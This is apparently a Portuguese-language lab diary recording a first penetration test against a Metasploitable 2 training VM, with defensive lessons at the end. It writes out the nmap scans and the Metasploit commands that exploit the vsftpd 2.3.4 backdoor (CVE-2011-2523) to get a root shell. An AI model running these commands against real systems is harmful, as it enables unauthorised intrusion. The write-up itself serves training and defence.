# 2026-12-15 — Meu primeiro acesso: do reconhecimento ao root 🏆

Segundo marco do dia (e o primeiro acesso a um sistema!). Exercício feito **inteiramente no meu laboratório isolado**, contra a máquina-alvo Metasploitable 2 — ambiente próprio, sem internet, feito para treino.

## Objetivo
Praticar o ciclo completo de um teste de intrusão básico: reconhecer, identificar uma falha e explorá-la de forma controlada — e, principalmente, entender **como se defende** dela.

## Ambiente
- **Atacante:** Kali Linux (192.168.146.129)
- **Alvo:** Metasploitable 2 (192.168.146.128)
- **Rede:** Host-only, isolada da internet

## O caminho (passo a passo)

### 1. Reconhecimento — descobrir portas e serviços
```
nmap 192.168.146.128
```
Resultado: **23 portas abertas** (um servidor seguro teria 2 ou 3). Superfície de ataque enorme.

### 2. Identificar as versões
```
nmap -sV 192.168.146.128
```
A porta 21 revelou: `vsftpd 2.3.4`. Saber a **versão** é o que permite pesquisar falhas conhecidas.

### 3. Pesquisar falha conhecida
```
searchsploit vsftpd 2.3.4
```
Encontrado: **vsftpd 2.3.4 - Backdoor Command Execution**. É o **CVE-2011-2523** — essa versão teve o código adulterado na origem, com um backdoor escondido que abre um shell de root.

### 4. Exploração controlada (Metasploit)
```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.146.128
set LHOST 192.168.146.129
run
```
Resultado: `Backdoor has been spawned!` e uma sessão **Meterpreter** aberta. Confirmado com `getuid` → **root**.

## O que aprendi
- O ciclo: **reconhecimento → versão → falha conhecida (CVE) → acesso**.
- `LHOST` é o endereço do atacante (pra onde o alvo "liga de volta"); `RHOSTS` é o alvo.
- Sempre conferir em **qual máquina** estou (o prompt diz: `kali@kali` = atacante, `msfadmin@metasploitable` = alvo).

## 🛡️ Como se defende disso (o lado mais importante)
1. **Software de fonte confiável + verificar integridade** (checksum/assinatura) — pegaria o código adulterado.
2. **Manter atualizado (patch management)** — a falha foi corrigida rápido; quem atualizava não era vulnerável.
3. **Reduzir a superfície de ataque** — fechar portas e serviços que não se usa; usar firewall.
4. **Monitorar (IDS/logs)** — uma conexão numa porta incomum é um sinal de alerta.

---

⚖️ Exercício 100% educacional, em ambiente próprio e isolado. O objetivo é aprender a atacar para saber defender.
